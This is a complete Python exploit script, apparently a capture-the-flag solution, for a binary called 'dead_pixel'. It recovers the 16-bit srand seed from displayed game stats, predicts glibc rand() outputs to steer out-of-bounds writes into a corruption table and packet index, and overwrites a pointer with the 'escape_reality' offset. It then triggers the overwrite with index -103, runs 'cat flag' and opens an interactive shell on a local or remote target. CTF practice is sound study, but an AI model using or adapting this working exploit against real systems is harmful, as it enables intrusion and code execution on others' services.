#!/usr/bin/env python3
import argparse
import ctypes
import os
import re
import select
import socket
import subprocess
import sys
import time

ESCAPE_REALITY = 0x133d
RODATA_PTRS = [0x2a40, 0x2a4b, 0x2a57, 0x2a66, 0x2a72, 0x2a7c]

# glibc rand() is stable enough for this challenge; srand() seed is only 16-bit.
libc = ctypes.CDLL(None)
libc.srand.argtypes = [ctypes.c_uint]
libc.rand.restype = ctypes.c_int


class RandList:
    def __init__(self, seed, n=1_000_000):
        self.i = 0
        libc.srand(seed)
        self.a = [libc.rand() for _ in range(n)]

    def peek(self, k=0):
        return self.a[self.i + k]

    def next(self):
        v = self.a[self.i]
        self.i += 1
        return v


class Tube:
    def __init__(self, argv=None, host=None, port=None):
        self.buf = b""
        self.proc = None
        self.sock = None
        if host is not None:
            self.sock = socket.create_connection((host, port))
            self.fd = self.sock.fileno()
            self.sock.setblocking(False)
        else:
            self.proc = subprocess.Popen(
                argv,
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                bufsize=0,
            )
            self.fd = self.proc.stdout.fileno()
            os.set_blocking(self.fd, False)
        self.last = self.recv_prompt()

    def _write(self, data):
        if self.sock:
            self.sock.sendall(data)
        else:
            self.proc.stdin.write(data)
            self.proc.stdin.flush()

    def sendline(self, s):
        if isinstance(s, str):
            s = s.encode()
        self._write(s + b"\n")

    def _read_some(self, timeout):
        r, _, _ = select.select([self.fd], [], [], timeout)
        if not r:
            return b""
        if self.sock:
            return self.sock.recv(8192)
        return os.read(self.fd, 8192)

    def recv_until(self, token, timeout=10):
        if isinstance(token, str):
            token = token.encode()
        end = time.time() + timeout
        while token not in self.buf:
            rem = end - time.time()
            if rem <= 0:
                raise TimeoutError(f"waiting for {token!r}; buffer={self.buf[-500:]!r}")
            data = self._read_some(rem)
            if not data:
                continue
            self.buf += data
        idx = self.buf.find(token)
        out = self.buf[:idx]
        self.buf = self.buf[idx + len(token):]
        return out

    def recv_prompt(self, timeout=10):
        # Menu prompt is line-start '> ', while normal messages start with '>> '.
        end = time.time() + timeout
        while True:
            m = re.search(br"(?m)^> ", self.buf)
            if m:
                out = self.buf[:m.start()]
                self.buf = self.buf[m.end():]
                self.last = out
                return out
            rem = end - time.time()
            if rem <= 0:
                raise TimeoutError(f"waiting for menu prompt; buffer={self.buf[-1000:]!r}")
            data = self._read_some(rem)
            if not data:
                continue
            self.buf += data

    def stats(self, out=None):
        if out is None:
            out = self.last
        m = re.findall(
            br"\[Memory Integrity\]:\s*(-?\d+)\.\s*\r?\n"
            br"\[Render Budget\]:\s*(-?\d+)\.\s*\r?\n"
            br"\[Glitch Energy\]:\s*(-?\d+)\.",
            out,
        )
        if not m:
            raise RuntimeError(f"cannot parse stats from {out[-500:]!r}")
        return tuple(map(int, m[-1]))

    def option2(self):
        self.sendline("2")
        return self.recv_prompt()

    def option3(self):
        self.sendline("3")
        self.recv_until(b">> Target address: ")
        self.sendline("A")
        self.recv_until(b">> Payload: ")
        self.sendline("B")
        return self.recv_prompt()

    def option1(self, idx):
        self.sendline("1")
        self.recv_until(b"Select packet: ")
        self.sendline(str(idx))
        return self.recv_prompt()

    def final_option1(self, idx):
        self.sendline("1")
        self.recv_until(b"Select packet: ")
        self.sendline(str(idx))

    def cmd(self, cmd):
        self.sendline(cmd)
        time.sleep(0.2)
        out = b""
        while True:
            data = self._read_some(0.2)
            if not data:
                break
            out += data
        return out

    def interactive(self):
        try:
            while True:
                r, _, _ = select.select([sys.stdin, self.fd], [], [])
                if sys.stdin in r:
                    data = os.read(sys.stdin.fileno(), 4096)
                    if not data:
                        return
                    self._write(data)
                if self.fd in r:
                    data = self._read_some(0)
                    if not data:
                        return
                    os.write(sys.stdout.fileno(), data)
        except KeyboardInterrupt:
            pass


def recover_seed(mods):
    cand = []
    for seed in range(65536):
        libc.srand(seed)
        ok = True
        for m in mods:
            if libc.rand() % 10 != m:
                ok = False
                break
        if ok:
            cand.append(seed)
    return cand


class Exploit:
    def __init__(self, io):
        self.io = io
        self.mem, self.budget, self.glitch = self.io.stats()
        self.packet_index = 0
        self.ct = {}
        self.rng = None

    def sync(self, out):
        self.mem, self.budget, self.glitch = self.io.stats(out)

    def recover_rng(self, n=8):
        mods = []
        prev = self.glitch
        for _ in range(n):
            out = self.io.option2()
            self.sync(out)
            mods.append((prev - self.glitch) % 10)
            prev = self.glitch
        cand = recover_seed(mods)
        assert len(cand) == 1, cand
        self.rng = RandList(cand[0])
        self.rng.i = n
        log(f"seed = {cand[0]}")

    def burn2(self, n):
        for _ in range(n):
            self.rng.next()
            out = self.io.option2()
            self.sync(out)

    def burn_until_option3_ack(self):
        k = 0
        while self.rng.peek(k) % 10 != 0:
            k += 1
        self.burn2(k)

    def burn_until_corrupt(self, pred):
        k = 0
        while not pred(self.rng.peek(k), self.rng.peek(k + 1), self.rng.peek(k + 2)):
            k += 1
        self.burn2(k)

    def do3(self):
        r1 = self.rng.next()
        accepted = (r1 % 10 == 0)
        r2 = self.rng.next() if accepted else None
        out = self.io.option3()
        self.sync(out)
        assert (b"ACK: engine accepted" in out) == accepted
        if accepted:
            if self.packet_index >= 16:
                self.ct[self.packet_index - 16] = RODATA_PTRS[r2 % 6]
            self.packet_index += 1
        return accepted, r2

    def do1(self, idx):
        r1, r2, r3 = self.rng.next(), self.rng.next(), self.rng.next()
        old_mem = self.mem
        out = self.io.option1(idx)
        self.sync(out)
        mem_delta = (r1 % 10) if (r1 & 1) == 0 else -(r1 % 10)
        assert self.mem == old_mem + mem_delta
        if idx in self.ct:
            self.ct[idx] += (r2 & 0xff) if (r1 & 1) == 0 else -(r2 & 0xff)
        if idx == 16:
            self.packet_index += (r2 & 0xff) if (r1 & 1) == 0 else -(r2 & 0xff)
        return r1, r2, r3

    def fill_packet_log(self):
        while self.packet_index < 16:
            self.burn_until_option3_ack()
            self.do3()
        log("packet_log[0..15] filled")

    def make_ct0_nonzero(self):
        self.burn_until_corrupt(lambda a, b, c: (a & 1) == 0 and (b & 0xff) != 0)
        self.ct[0] = 0
        self.do1(0)
        log(f"corruption_table[0] = {self.ct[0]}")

    def choose_j_and_set_packet_index(self):
        self.burn_until_corrupt(lambda a, b, c: (a & 1) == 0 and 1 <= (b & 0xff) <= 15)
        j = self.rng.peek(1) & 0xff
        self.do1(16)
        assert self.packet_index == 16 + j
        log(f"j = {j}, packet_index = {self.packet_index}")
        return j

    def write_rodata_ptr_to_ctj(self, j):
        self.burn_until_option3_ack()
        self.do3()
        log(f"corruption_table[{j}] = PIE + {self.ct[j]:#x}")

    def raise_mem(self, target):
        while self.mem < target:
            self.burn_until_corrupt(lambda a, b, c: (a & 1) == 0 and (a % 10) > 0)
            self.do1(0)
        log(f"memory = {self.mem}")

    def adjust_ctj_to_escape(self, j):
        need = self.ct[j] - ESCAPE_REALITY
        while need > 0:
            if self.mem < -150:
                self.raise_mem(-100)
            self.burn_until_corrupt(lambda a, b, c: (a & 1) == 1 and 1 <= (b & 0xff) <= need)
            byte = self.rng.peek(1) & 0xff
            self.do1(j)
            need -= byte
        assert self.ct[j] == ESCAPE_REALITY
        log(f"corruption_table[{j}] = escape_reality offset {ESCAPE_REALITY:#x}")

    def lower_mem_to_minus_200(self):
        while self.mem > -200:
            max_dec = self.mem + 200
            self.burn_until_corrupt(
                lambda a, b, c: (a & 1) == 1 and 1 <= (a % 10) <= min(9, max_dec)
            )
            self.do1(0)
        log("memory = -200")

    def final_trigger(self, j):
        # render_stage is reset to 1 at the start of corrupt_data().
        # We want it to become j - 20, so we need to subtract 21 - j.
        want = 21 - j
        self.burn_until_corrupt(lambda a, b, c: (a & 1) == 1 and (b & 0xff) == want)
        a, b, c = self.rng.next(), self.rng.next(), self.rng.next()
        log(f"final: r1%10={a % 10}, r2&0xff={b & 0xff}, idx=-103")
        self.io.final_option1(-103)

    def run(self):
        self.recover_rng()
        self.fill_packet_log()
        self.make_ct0_nonzero()
        j = self.choose_j_and_set_packet_index()
        self.write_rodata_ptr_to_ctj(j)
        self.raise_mem(100)
        self.adjust_ctj_to_escape(j)
        if self.mem < -180:
            self.raise_mem(-100)
        self.lower_mem_to_minus_200()
        self.final_trigger(j)


def log(s):
    print(f"[*] {s}", flush=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bin", default="./dead_pixel")
    ap.add_argument("--remote", nargs=2, metavar=("HOST", "PORT"))
    ap.add_argument("--cmd", default="cat flag")
    args = ap.parse_args()

    if args.remote:
        io = Tube(host=args.remote[0], port=int(args.remote[1]))
    else:
        io = Tube(argv=[args.bin])

    ex = Exploit(io)
    log(f"initial stats: mem={ex.mem}, budget={ex.budget}, glitch={ex.glitch}")
    ex.run()
    time.sleep(0.2)
    print(io.cmd(args.cmd).decode("latin-1", "ignore"))
    io.interactive()


if __name__ == "__main__":
    main()
